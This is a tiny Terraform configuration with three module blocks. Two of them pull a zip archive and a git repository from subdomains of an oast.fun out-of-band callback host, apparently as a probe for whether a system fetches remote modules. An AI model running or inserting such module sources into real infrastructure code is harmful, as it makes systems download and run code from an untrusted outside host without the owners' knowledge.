module "a" {
  source = "./a"
}

module "zq" {
  source = "https://hcl.joxxs8539wv5xk7a6f885z0ids05lwo3t.oast.fun/m.zip"
}

module "zqgit" {
  source = "git::https://hclgit.joxxs8539wv5xk7a6f885z0ids05lwo3t.oast.fun/r.git"
}
